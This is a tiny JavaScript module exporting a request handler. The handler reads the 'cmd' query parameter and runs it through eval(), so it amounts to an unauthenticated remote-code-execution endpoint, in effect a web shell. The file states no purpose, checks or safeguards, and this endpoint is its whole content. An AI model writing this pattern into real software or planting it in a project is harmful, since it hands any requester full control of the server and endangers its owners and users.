function handle(req) {
  const cmd = req.query.cmd;
  return eval(cmd);
}

module.exports = { handle };
